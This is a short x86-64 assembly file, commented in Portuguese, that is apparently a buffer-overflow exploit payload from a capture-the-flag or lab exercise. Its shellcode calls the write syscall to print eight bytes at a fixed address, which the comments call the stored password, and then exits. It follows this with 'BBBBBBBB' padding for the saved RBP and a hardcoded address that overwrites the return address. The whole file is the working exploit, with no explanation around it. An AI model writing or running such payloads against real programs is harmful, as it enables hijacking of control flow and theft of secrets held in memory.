.intel_syntax noprefix
.text

# Imprime a senha armazenada na memoria
nop
mov eax, 1
mov edi, 1
mov esi, 0x404038
mov edx, 8
syscall

# Encerra o programa
mov eax, 60
xor edi, edi
syscall

# Preenchimento do RBP
.ascii "BBBBBBBB"

# Sobrescreve o endereco de retorno
.quad 0x00007fffffffdc30
